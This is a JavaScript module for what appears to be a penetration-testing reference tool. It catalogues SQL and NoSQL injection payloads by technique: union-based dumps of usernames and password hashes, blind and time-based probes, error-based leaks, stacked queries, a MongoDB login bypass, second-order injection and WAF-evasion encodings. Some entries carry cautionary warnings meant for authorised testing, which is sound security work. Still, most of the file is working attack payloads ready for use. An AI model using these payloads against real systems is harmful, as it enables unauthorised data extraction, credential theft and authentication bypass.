const MATCHES_ALL_ROWS = 'OR makes the condition true for every row. If the input reaches an UPDATE or DELETE, all rows change, so try it only where you know the query just reads.'
const CHANGES_DATA = 'Changes data in the database. Run it only against a record you created for the test, with the owner\'s approval, and undo it afterwards.'
const SECRET_DATA = 'Returns stored credentials. Take one row at most, or count the rows, and redact it in your notes.'
const HOLDS_CONNECTION = 'Holds a database connection while it waits. Send one at a time; many together can take the site down.'

const SQL_INJECTION_CATEGORIES = {
  UNION_BASED: 'Union-Based',
  BOOLEAN_BLIND: 'Boolean-Based Blind',
  TIME_BASED_BLIND: 'Time-Based Blind',
  ERROR_BASED: 'Error-Based',
  STACKED_QUERIES: 'Stacked Queries',
  NOSQL: 'NoSQL Injection',
  SECOND_ORDER: 'Second-Order',
  WAF_BYPASS: 'WAF Bypass'
};

const payloads = {
  UNION_BASED: [
    {
      name: 'Basic Union Select',
      description: 'Find the number of columns',
      payload: `' UNION SELECT NULL,NULL,NULL-- -`,
      explanation: 'Add or remove NULLs until the error goes away. Oracle also needs FROM dual at the end.'
    },
    {
      name: 'Extract User Data',
      warning: SECRET_DATA,
      description: 'Dump username and password hashes',
      payload: `' UNION SELECT username, password, email FROM users-- -`,
      explanation: 'Retrieves sensitive data from users table after matching column count.'
    },
    {
      name: 'Database Version (MySQL)',
      description: 'Version, user and database name',
      payload: `' UNION SELECT version(), user(), database()-- -`,
      explanation: 'For PostgreSQL use version(), current_user, current_database(). For SQL Server use @@version, SYSTEM_USER, DB_NAME().'
    },
    {
      name: 'Table Enumeration',
      description: 'List all tables in database',
      payload: `' UNION SELECT table_name, table_schema, NULL FROM information_schema.tables-- -`,
      explanation: 'Enumerates database structure via information_schema (MySQL/PostgreSQL).'
    },
    {
      name: 'Column Enumeration',
      description: 'List columns in specific table',
      payload: `' UNION SELECT column_name, data_type, NULL FROM information_schema.columns WHERE table_name='users'-- -`,
      explanation: 'Discovers sensitive columns before targeted extraction.'
    },
    {
      name: 'File Read (MySQL)',
      description: 'Read a file on the database server',
      payload: `' UNION SELECT LOAD_FILE('/etc/hostname'), NULL, NULL-- -`,
      explanation: 'Needs the FILE privilege, and secure_file_priv must allow the path. Most current servers block it.'
    }
  ],

  BOOLEAN_BLIND: [
    {
      name: 'First Character Check',
      description: 'Read a value one character at a time',
      payload: `' AND SUBSTRING((SELECT version()),1,1)='8'-- -`,
      explanation: 'True when the first character matches. Reading the version proves the point without touching user data.'
    },
    {
      name: 'True and False Pair',
      description: 'Send both and compare the pages',
      payload: `' AND 1=1-- -
' AND 1=2-- -`,
      explanation: 'If the first page looks normal and the second does not, the input reaches the query.'
    },
    {
      name: 'User Existence',
      description: 'Check if user exists in database',
      payload: `' AND (SELECT COUNT(*) FROM users WHERE username='admin')>0-- -`,
      explanation: 'Returns true if admin user exists, false otherwise.'
    },
    {
      name: 'Conditional Error (MySQL)',
      description: 'Cause an error only when a condition is true',
      payload: `' AND IF(1=1,(SELECT table_name FROM information_schema.tables),1)-- -`,
      explanation: 'True makes the subquery return many rows, which is an error. Change to 1=2 and the error goes away.'
    },
    {
      name: 'Half-Split Search',
      description: 'Find a character in about seven requests',
      payload: `' AND ASCII(SUBSTRING((SELECT version()),1,1))>52-- -`,
      explanation: 'Halve the range each time instead of trying every character.'
    }
  ],

  TIME_BASED_BLIND: [
    {
      name: 'Sleep (MySQL)',
      warning: HOLDS_CONNECTION,
      description: 'Confirm injection with a delay',
      payload: `' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -`,
      explanation: 'The inner SELECT makes it wait once. A bare SLEEP(5) can wait once for every row in the table.'
    },
    {
      name: 'Conditional Sleep (MySQL)',
      warning: HOLDS_CONNECTION,
      description: 'Wait only if a condition is true',
      payload: `' AND (SELECT 1 FROM (SELECT IF(1=1,SLEEP(5),0))x)-- -`,
      explanation: 'Replace 1=1 with your question. A slow answer means yes.'
    },
    {
      name: 'Value by Delay (MySQL)',
      warning: HOLDS_CONNECTION,
      description: 'Read a value one character at a time',
      payload: `' AND (SELECT 1 FROM (SELECT IF(SUBSTRING(version(),1,1)='8',SLEEP(5),0))x)-- -`,
      explanation: 'Slow when the character matches. sqlmap can automate this with --technique=T.'
    },
    {
      name: 'WAITFOR (MSSQL)',
      warning: HOLDS_CONNECTION,
      description: 'MSSQL time-based injection',
      payload: `'; WAITFOR DELAY '00:00:05'-- -`,
      explanation: 'Microsoft SQL Server equivalent to SLEEP().'
    },
    {
      name: 'pg_sleep (PostgreSQL)',
      warning: HOLDS_CONNECTION,
      description: 'Delay without needing a second statement',
      payload: `' AND 1=(SELECT 1 FROM pg_sleep(5))-- -`,
      explanation: 'Works inside a WHERE clause, so stacked queries are not needed.'
    },
    {
      name: 'Oracle Time Delay',
      warning: HOLDS_CONNECTION,
      description: 'Delay that works inside a query',
      payload: `' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('rootbook',5)-- -`,
      explanation: 'DBMS_LOCK.SLEEP is a procedure and cannot run inside a query. This function can, if the account may use DBMS_PIPE.'
    }
  ],

  ERROR_BASED: [
    {
      name: 'extractvalue (MySQL)',
      description: 'Show a value in an XML error',
      payload: `' AND extractvalue(1, concat(0x7e, (SELECT version())))-- -`,
      explanation: 'The error message contains the value, cut off after 32 characters.'
    },
    {
      name: 'updatexml (MySQL)',
      description: 'The same idea with another function',
      payload: `' AND updatexml(1, concat(0x7e, (SELECT current_user())), 1)-- -`,
      explanation: 'Try it when extractvalue is filtered. It fails before anything is updated.'
    },
    {
      name: 'Type Conversion (MSSQL)',
      description: 'MSSQL error-based injection',
      payload: `' AND 1=CONVERT(INT, (SELECT @@version))-- -`,
      explanation: 'Type conversion error reveals MSSQL version and system info.'
    },
    {
      name: 'Type Conversion (PostgreSQL)',
      description: 'Show a value in a conversion error',
      payload: `' AND 1=CAST((SELECT version()) AS INT)-- -`,
      explanation: 'The error quotes the text that could not be turned into a number.'
    },
    {
      name: 'Type Conversion (Oracle)',
      description: 'Show a value in a conversion error',
      payload: `' AND 1=TO_NUMBER((SELECT banner FROM v$version WHERE ROWNUM=1))-- -`,
      explanation: 'Newer Oracle versions may leave the value out of the message.'
    }
  ],

  STACKED_QUERIES: [
    {
      name: 'Harmless Second Statement',
      description: 'Check whether stacked queries work at all',
      payload: `'; SELECT 1-- -`,
      explanation: 'No error suggests a second statement is accepted. Confirm with a delay: it changes nothing.'
    },
    {
      name: 'Update Your Own Test Record',
      warning: CHANGES_DATA,
      description: 'Show that data can be changed',
      payload: `'; UPDATE users SET display_name='rootbook-probe' WHERE username='{YOUR_TEST_USER}'-- -`,
      explanation: 'Always keep the WHERE clause. Without it, every row changes.'
    },
    {
      name: 'Delayed Second Statement (MSSQL)',
      warning: HOLDS_CONNECTION,
      description: 'Confirm stacked queries with a delay',
      payload: `'; IF (1=1) WAITFOR DELAY '00:00:05'-- -`,
      explanation: 'SQL Server accepts stacked queries with most drivers.'
    },
    {
      name: 'Delayed Second Statement (PostgreSQL)',
      warning: HOLDS_CONNECTION,
      description: 'Confirm stacked queries with a delay',
      payload: `'; SELECT pg_sleep(5)-- -`,
      explanation: 'Works where the driver sends the text as a simple query.'
    },
    {
      name: 'Check Your Rights (MSSQL)',
      description: 'See whether the account is an administrator',
      payload: `' AND IS_SRVROLEMEMBER('sysadmin')=1-- -`,
      explanation: 'A true answer shows the full impact, so there is no need to create accounts or change procedures.'
    }
  ],

  NOSQL: [
    {
      name: 'MongoDB Query Bypass',
      description: 'Authentication bypass via query object',
      payload: `{"username": {"$ne": null}, "password": {"$ne": null}}`,
      explanation: 'MongoDB: Returns all docs where username and password are not null (auth bypass).'
    },
    {
      name: 'NoSQL Union',
      description: 'Extract data from NoSQL database',
      payload: `{"$or": [{"username": "admin"}, {"isAdmin": true}]}`,
      explanation: 'Returns matching documents. Used for data extraction.'
    },
    {
      name: 'JavaScript Injection',
      description: 'Inject JavaScript in NoSQL context',
      payload: `{"$where": "this.username == 'admin' && this.password.length > 5"}`,
      explanation: 'MongoDB $where operator executes JavaScript code.'
    },
    {
      name: 'RegEx Matching',
      description: 'Use regex for blind extraction',
      payload: `{"password": {"$regex": "^a.*"}}`,
      explanation: 'Returns docs where password starts with "a". Blind injection via regex.'
    },
    {
      name: 'CouchDB Selector',
      description: 'Match any document',
      payload: `{"selector": {"username": "admin", "_id": {"$gt": null}}}`,
      explanation: 'Everything sorts after null, so the _id condition is always true.'
    }
  ],

  SECOND_ORDER: [
    {
      name: 'Stored Injection',
      description: 'Save it now, trigger it later',
      payload: `username: rootbook'||'probe`,
      explanation: 'If the name later shows as rootbookprobe, the saved value was put into a query. On MySQL use a space instead of ||.'
    },
    {
      name: 'Profile Field',
      description: 'Save a quote in a profile field and watch later pages',
      payload: `email: tester+'probe@pentest.example`,
      explanation: 'An error in a later email, export or admin page shows that the saved value reaches a query.'
    },
    {
      name: 'Comment Used in a Report',
      description: 'Trigger on report generation',
      payload: `comment: rootbook' AND 1=CAST((SELECT version()) AS INT)-- -`,
      explanation: 'An error in the generated report confirms it. It only reads the version.'
    },
    {
      name: 'Saved Search',
      description: 'Trigger when the saved search is opened',
      payload: `search_query: rootbook' UNION SELECT version()-- -`,
      explanation: 'The version shows up in the saved search results. Match the number of columns first.'
    }
  ],

  WAF_BYPASS: [
    {
      name: 'Comment Obfuscation',
      description: 'Hide injection in comments',
      payload: `' /*!50000UNION*/ SELECT 1,2,3-- -`,
      explanation: 'MySQL version-specific comment. WAF may not detect /*! */ syntax.'
    },
    {
      name: 'Case Variation',
      description: 'Alter case to evade filters',
      payload: `' UnIoN SeLeCt NULL,NULL,NULL-- -`,
      explanation: 'Case-insensitive WAF bypass. Keyword detection fails on mixed case.'
    },
    {
      name: 'Newline After a Comment (MySQL)',
      description: 'Hide the statement on the next line',
      payload: `'%0AUNION--%20x%0ASELECT%201,2,3--%20-`,
      explanation: 'MySQL ignores the rest of a comment line, but some filters stop reading there.'
    },
    {
      name: 'Comments Instead of Spaces',
      warning: MATCHES_ALL_ROWS,
      description: 'Replace spaces with inline comments',
      payload: `'/**/OR/**/'1'='1`,
      explanation: 'Every common database treats /**/ as a space.'
    },
    {
      name: 'Hex Encoding',
      warning: MATCHES_ALL_ROWS,
      description: 'Encode keywords in hexadecimal',
      payload: `' OR 0x31=0x31-- -`,
      explanation: 'MySQL and SQL Server. Avoids the 1=1 and quoted patterns that simple filters look for.'
    },
    {
      name: 'Double URL Encoding',
      warning: MATCHES_ALL_ROWS,
      description: 'Encode special characters twice',
      payload: `%2527%2520OR%2520%25271%2527%253D%25271`,
      explanation: 'Becomes \' OR \'1\'=\'1 after two rounds of decoding. Works only if the application decodes a second time.'
    },
    {
      name: 'Built-Up String',
      description: 'Avoid a filtered word inside a string',
      payload: `' AND username=CONCAT('ad','min')-- -`,
      explanation: 'Only values can be built this way. Keywords such as UNION cannot.'
    }
  ]
};

export function getAllCategories() {
  return Object.entries(SQL_INJECTION_CATEGORIES).map(([key, label]) => ({
    key,
    label
  }));
}

export function getPayloadsByCategory(categoryKey) {
  const categoryPayloads = payloads[categoryKey];
  return categoryPayloads || [];
}

export function getAllPayloads() {
  const allPayloads = [];
  Object.keys(payloads).forEach(category => {
    allPayloads.push(...payloads[category]);
  });
  return allPayloads;
}

export function searchPayloads(query) {
  const lowerQuery = query.toLowerCase();
  return getAllPayloads().filter(
    payload =>
      payload.name.toLowerCase().includes(lowerQuery) ||
      payload.description.toLowerCase().includes(lowerQuery) ||
      payload.payload.toLowerCase().includes(lowerQuery)
  );
}

export const COMMON_VULNERABLE_PARAMETERS = [
  { name: 'Login', example: 'username parameter in login form' },
  { name: 'Search', example: 'search box that queries database' },
  { name: 'Product Filter', example: 'filter by category/price' },
  { name: 'User ID', example: 'URL parameter like ?id=123' },
  { name: 'Comment', example: 'user-generated comments stored in DB' },
  { name: 'Email', example: 'newsletter signup or profile email' },
  { name: 'Sort Parameter', example: 'sort=name or sort=date' },
  { name: 'Page Number', example: 'pagination ?page=1' }
];

export const DATABASE_INFO = {
  MySQL: {
    version: 'SELECT VERSION()',
    user: 'SELECT USER()',
    database: 'SELECT DATABASE()',
    tables: 'SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE()',
    comments: '-- or #'
  },
  PostgreSQL: {
    version: 'SELECT version()',
    user: 'SELECT user',
    database: 'SELECT current_database()',
    tables: 'SELECT table_name FROM information_schema.tables WHERE table_schema=\'public\'',
    comments: '-- or /* */'
  },
  MSSQL: {
    version: 'SELECT @@version',
    user: 'SELECT user_name()',
    database: 'SELECT DB_NAME()',
    tables: 'SELECT name FROM sysobjects WHERE xtype=\'U\'',
    comments: '-- or /* */'
  },
  Oracle: {
    version: 'SELECT banner FROM v$version',
    user: 'SELECT user FROM dual',
    database: 'SELECT name FROM v$database',
    tables: 'SELECT table_name FROM user_tables',
    comments: '-- or /* */'
  },
  SQLite: {
    version: 'SELECT sqlite_version()',
    user: 'N/A',
    database: 'PRAGMA database_list',
    tables: 'SELECT name FROM sqlite_master WHERE type=\'table\'',
    comments: '--'
  }
};
